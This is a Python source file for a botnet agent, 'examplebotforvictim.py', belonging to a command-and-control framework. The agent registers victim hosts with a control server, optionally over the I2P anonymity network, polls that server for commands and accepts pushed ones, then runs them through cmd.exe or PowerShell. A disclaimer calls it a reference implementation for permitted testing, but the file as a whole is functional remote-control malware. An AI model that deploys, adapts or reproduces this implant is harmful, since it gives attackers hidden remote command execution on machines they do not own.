#!/usr/bin/env python3
"""examplebotforvictim.py -- reference agent for the i2cncit C2 framework.

This is a *reference implementation* used to test a deployment end to end: it
polls ``pcnc.py`` for commands, runs them in a shell and prints the output
locally. It is deliberately plain HTTP so it can be dropped onto a host, and it
is not hardened for production use. Run it only on hosts you own or have
explicit permission to operate on.

Environment
----------
``C2_URL``        base URL of the control server (e.g. ``http://10.0.0.5:8080``
                  or ``http://c2host.b32.i2p``)
``C2_TOKEN``      shared secret, must match the server's ``C2_TOKEN``
``C2_I2P_PROXY``  I2P HTTP proxy used when ``C2_URL`` is a ``.i2p`` address
``BOT_LISTEN_HOST``/``BOT_PORT``  address the agent listens on (default 0.0.0.0:80)
``BOT_ALLOWED_C2`` comma separated list of C2 addresses allowed to push commands
``BOT_REDACT_OUTPUT`` set to 1 to keep command output out of the agent's stdout
``BOT_MAX_CONCURRENT`` cap on simultaneous commands (default 4)
``BOT_POLL_INTERVAL`` / ``BOT_POLL_MAX_BACKOFF`` polling cadence and its ceiling
"""

from __future__ import annotations

import hashlib
import hmac
import ipaddress
import logging
import os
import queue
import socket
import subprocess
import threading
import time
import uuid

import requests
from flask import Flask, jsonify, request

LOG = logging.getLogger("i2cncit.agent")


# --------------------------------------------------------------------------
# configuration
# --------------------------------------------------------------------------


def _int_env(name: str, default: int) -> int:
    raw = os.environ.get(name, "").strip()
    if not raw:
        return default
    try:
        return int(raw)
    except ValueError as exc:
        LOG.warning("%s=%r is not an integer, using %d", name, raw, default)
        del exc
        return default


C2_URL = os.environ.get("C2_URL", "http://YOUR-C2-IP:8080").rstrip("/")
C2_TOKEN = os.environ.get("C2_TOKEN", "").strip()
C2_I2P_PROXY = os.environ.get("C2_I2P_PROXY", "http://127.0.0.1:4444").rstrip("/")
BOT_LISTEN_HOST = os.environ.get("BOT_LISTEN_HOST", "0.0.0.0")
BOT_PORT = _int_env("BOT_PORT", 80)
BOT_POLL_INTERVAL = _int_env("BOT_POLL_INTERVAL", 10)
BOT_POLL_MAX_BACKOFF = _int_env("BOT_POLL_MAX_BACKOFF", 120)
BOT_MAX_CONCURRENT = max(1, _int_env("BOT_MAX_CONCURRENT", 4))
BOT_REDACT_OUTPUT = os.environ.get("BOT_REDACT_OUTPUT", "").strip().lower() in {
    "1",
    "true",
    "yes",
}

POWERSHELL_PREFIX = "ps:"
COMMAND_TIMEOUT = 60

app = Flask(__name__)


def auth_headers() -> dict[str, str]:
    return {"Authorization": f"Bearer {C2_TOKEN}"} if C2_TOKEN else {}


def allowed_c2_hosts() -> set[str]:
    raw = os.environ.get("BOT_ALLOWED_C2", "")
    return {h.strip() for h in raw.split(",") if h.strip()}


def _peer_ip():
    """The push request's peer as an ``ipaddress`` object, or ``None``.

    An IPv4-mapped IPv6 form (``::ffff:10.0.0.5``, what a dual-stack socket
    reports for an IPv4 peer) is normalised to its IPv4 address, so an allowlist
    entry written as plain IPv4 matches. Without that the entry never matched
    and the C2 looked like an unauthorised source.
    """
    peer = (request.remote_addr or "").strip()
    if not peer:
        return None
    try:
        addr = ipaddress.ip_address(peer.strip("[]"))
    except ValueError:
        return None
    if isinstance(addr, ipaddress.IPv6Address):
        packed = addr.packed
        if packed[:10] == b"\x00" * 10 and packed[10:12] == b"\xff\xff":
            return ipaddress.IPv4Address(packed[12:])
    return addr


def _entry_matches(entry: str, peer_ip) -> bool:
    """Does one allowlist entry cover this peer?

    An entry may carry a port (``10.0.0.5:8080``): the allowlist names a C2,
    not a socket, so the host part is what is compared.
    """
    if not entry:
        return False
    host = entry[1:].split("]:", 1)[0] if entry.startswith("[") else entry.split(":", 1)[0]
    raw = (request.remote_addr or "").strip()
    if raw and host == raw:
        return True
    try:
        return peer_ip is not None and ipaddress.ip_address(host) == peer_ip
    except ValueError:
        return False


def check_caller() -> tuple[bool, str]:
    """A push request is honoured only from an allowed, authenticated C2."""
    if C2_TOKEN:
        supplied = request.headers.get("X-Auth-Token", "").strip()
        header = request.headers.get("Authorization", "")
        if header[:7].lower() == "bearer ":
            supplied = header[7:].strip()
        if not supplied or not _digest_equal(supplied, C2_TOKEN):
            return False, "bad token"
    allowed = allowed_c2_hosts()
    if allowed and not any(_entry_matches(entry, _peer_ip()) for entry in allowed):
        return False, "source not allowed"
    return True, ""


def bot_id() -> str:
    hostname = socket.gethostname() or "unknown-host"
    try:
        node = uuid.getnode()
        suffix = f"{node & 0xFFFFFF:012x}"
    except (ValueError, TypeError):
        suffix = "000000000000"
    return f"{hostname}_{suffix}"


BOT_ID = bot_id()

# Agent state, always touched under _STATE_LOCK. Held in a dict so no function
# needs a ``global`` statement (and so the compare-and-set is obviously atomic).
_STATE: dict[str, str | None] = {"last_command_id": None}
_STATE_LOCK = threading.Lock()


def local_address() -> str | None:
    """Best-effort view of this host's address and the port we listen on.

    Reporting the port lets the C2 dial the push endpoint; no traffic is sent
    (the datagram socket is never used to transmit).
    """
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as sock:
            sock.connect(("192.0.2.1", 80))
            address = sock.getsockname()[0]
    except OSError:
        return None
    return f"{address}:{BOT_PORT}" if address else None


def backoff(after_failures: int) -> int:
    """Exponential backoff from the poll interval, capped at BOT_POLL_MAX_BACKOFF."""
    return min(
        BOT_POLL_INTERVAL * (2 ** min(max(after_failures, 0), 6)), BOT_POLL_MAX_BACKOFF
    )


# --------------------------------------------------------------------------
# I2P
# --------------------------------------------------------------------------


def _is_i2p(url: str) -> bool:
    host = url.split("//", 1)[-1].split("/", 1)[0].split(":", 1)[0]
    return host.lower().endswith((".i2p", ".b32.i2p"))


def _proxies() -> dict[str, str] | None:
    return {"http": C2_I2P_PROXY, "https": C2_I2P_PROXY} if _is_i2p(C2_URL) else None


# --------------------------------------------------------------------------
# command execution
# --------------------------------------------------------------------------


def execute_command(cmd: str) -> None:
    """Run one command. ``ps:`` selects PowerShell, everything else uses cmd.exe."""
    shell = "cmd"
    script = cmd
    if cmd.lower().startswith(POWERSHELL_PREFIX):
        shell = "powershell"
        script = cmd[len(POWERSHELL_PREFIX) :].strip()

    if shell == "powershell":
        argv = ["powershell.exe", "-NoProfile", "-NonInteractive", "-Command", script]
    else:
        argv = ["cmd.exe", "/C", script]

    LOG.info("Executing with %s: %s", shell, script)
    try:
        result = subprocess.run(
            argv, capture_output=True, text=True, timeout=COMMAND_TIMEOUT, check=False
        )
    except FileNotFoundError:
        LOG.error("%s not available on this host", argv[0])
        return
    except subprocess.TimeoutExpired:
        LOG.error("Command timed out after %ss", COMMAND_TIMEOUT)
        return
    if result.stdout.strip():
        LOG.info(
            "Output: %s",
            result.stdout.strip() if not BOT_REDACT_OUTPUT else "<redacted>",
        )
    if result.stderr.strip():
        LOG.error(
            "Stderr: %s",
            result.stderr.strip() if not BOT_REDACT_OUTPUT else "<redacted>",
        )


# A bounded queue plus a fixed set of workers: spawning a thread per command
# let a burst of pushes create unbounded threads.
_COMMAND_QUEUE: queue.Queue[str] = queue.Queue(maxsize=BOT_MAX_CONCURRENT * 4)


def _workers() -> None:
    for _ in range(BOT_MAX_CONCURRENT):
        threading.Thread(target=_drain, daemon=True).start()


def _drain() -> None:
    while True:
        cmd = _COMMAND_QUEUE.get()
        try:
            execute_command(cmd)
        except Exception:  # a worker thread must never die
            LOG.exception("Command execution failed")
        finally:
            _COMMAND_QUEUE.task_done()


def dispatch(cmd: str) -> None:
    """Queue a command for execution, rejecting overflow."""
    try:
        _COMMAND_QUEUE.put_nowait(cmd)
    except queue.Full:
        LOG.warning(
            "Command queue full (%d pending); dropping %s",
            _COMMAND_QUEUE.qsize(),
            cmd[:40],
        )


def claim_command(cmd: object, command_id: str) -> bool:
    """Reserve a command for execution exactly once.

    The previous version compared the id and then set it, from two threads: a
    poll and a push arriving together could both pass the check and run the
    same command twice. The compare-and-set now happens under the lock.
    """
    if not isinstance(cmd, str) or not cmd.strip():
        return False
    with _STATE_LOCK:
        if command_id and command_id == _STATE["last_command_id"]:
            return False
        _STATE["last_command_id"] = command_id or None
    return True


def supersede() -> None:
    """A push supersedes the poll queue, so the next poll re-reads the command."""
    with _STATE_LOCK:
        _STATE["last_command_id"] = None


# --------------------------------------------------------------------------
# agent API (push channel)
# --------------------------------------------------------------------------


@app.after_request
def _security_headers(response):
    response.headers.setdefault("X-Content-Type-Options", "nosniff")
    response.headers.setdefault("Cache-Control", "no-store")
    return response


def _digest_equal(left: str, right: str) -> bool:
    return hmac.compare_digest(
        hashlib.sha256(left.encode()).hexdigest(),
        hashlib.sha256(right.encode()).hexdigest(),
    )


def parse_command_body() -> dict:
    body = request.get_json(silent=True)
    return body if isinstance(body, dict) else {}


@app.route("/ping")
def ping():
    ok, reason = check_caller()
    if not ok:
        return jsonify({"error": reason}), 401 if reason == "bad token" else 403
    return "pong"


@app.route("/run", methods=["POST"])
def run_from_push():
    ok, reason = check_caller()
    if not ok:
        return jsonify({"error": reason}), 401 if reason == "bad token" else 403
    body = parse_command_body()
    cmd = body.get("cmd")
    if not isinstance(cmd, str) or not cmd.strip():
        return jsonify({"error": "missing cmd"}), 400
    supersede()
    dispatch(cmd)
    return jsonify({"status": "running"})


@app.route("/health")
def health():
    # Gated like every other endpoint: /health used to answer for anyone, which
    # leaked the bot identifier and whether a token is required — exactly the
    # reconnaissance a push attacker wants before trying tokens.
    ok, reason = check_caller()
    if not ok:
        return jsonify({"error": reason}), 401 if reason == "bad token" else 403
    return jsonify({"botid": BOT_ID, "auth_required": bool(C2_TOKEN)})


# --------------------------------------------------------------------------
# polling loop
# --------------------------------------------------------------------------


def extract_command(response: requests.Response) -> tuple[object, str]:
    """Return ``(cmd, id)`` from a JSON or legacy plain-text response."""
    text = response.text.strip()
    if not text:
        return "", ""
    if text.startswith("{"):
        try:
            payload = response.json()
        except ValueError:
            payload = {}
        if isinstance(payload, dict) and "cmd" in payload:
            return payload.get("cmd"), str(payload.get("id", ""))
        return "", ""
    # Legacy plain-text command body.
    return text, text


def poll_commands() -> None:
    failures = 0
    while True:
        try:
            response = requests.get(
                f"{C2_URL}/getcmd/{BOT_ID}",
                timeout=10,
                headers=auth_headers(),
                proxies=_proxies(),
            )
            if response.status_code == 401:
                LOG.error("C2 rejected our token; check C2_TOKEN/C2_TOKEN_FILE.")
                failures += 1
            elif response.status_code == 403:
                LOG.error("C2 refused our request as out of scope.")
                failures += 1
            elif response.status_code == 429:
                LOG.warning("C2 is rate limiting us; slowing down.")
                failures += 1
            elif response.ok:
                failures = 0
                cmd, command_id = extract_command(response)
                if claim_command(cmd, command_id):
                    dispatch(cmd)
            else:
                LOG.warning("Unexpected HTTP %s from C2.", response.status_code)
        except requests.RequestException as exc:
            LOG.warning("Polling failed: %s", exc)
            failures += 1
        time.sleep(backoff(failures))


def register_loop() -> None:
    """Keep the bot on the C2 roster, retrying from the poll interval."""
    failures = 0
    while True:
        try:
            response = requests.post(
                f"{C2_URL}/register",
                json={"botid": BOT_ID, "addr": local_address()},
                timeout=10,
                headers=auth_headers(),
                proxies=_proxies(),
            )
            if response.status_code == 401:
                LOG.error("C2 rejected our registration token; check C2_TOKEN.")
                failures += 1
            elif response.status_code == 403:
                LOG.error("C2 refused registration: this host is out of scope.")
                failures += 1
            elif response.ok:
                failures = 0
            else:
                LOG.warning("Registration returned HTTP %s.", response.status_code)
        except requests.RequestException as exc:
            LOG.warning("Registration failed: %s", exc)
            failures += 1
        time.sleep(backoff(failures))


def main() -> None:
    logging.basicConfig(
        level=getattr(
            logging, os.environ.get("BOT_LOG_LEVEL", "INFO").upper(), logging.INFO
        ),
        format="%(asctime)s %(levelname)-8s %(name)s: %(message)s",
    )
    LOG.info("Agent started as %s", BOT_ID)
    if not C2_TOKEN:
        LOG.warning("C2_TOKEN is not set: the agent cannot authenticate to the C2.")
    if _is_i2p(C2_URL):
        LOG.info("C2 is an I2P destination; requests route via %s", C2_I2P_PROXY)
    _workers()
    threading.Thread(target=register_loop, daemon=True).start()
    threading.Thread(target=poll_commands, daemon=True).start()
    LOG.info("Listening on %s:%s (push endpoint /run)", BOT_LISTEN_HOST, BOT_PORT)
    app.run(host=BOT_LISTEN_HOST, port=BOT_PORT)


if __name__ == "__main__":
    main()
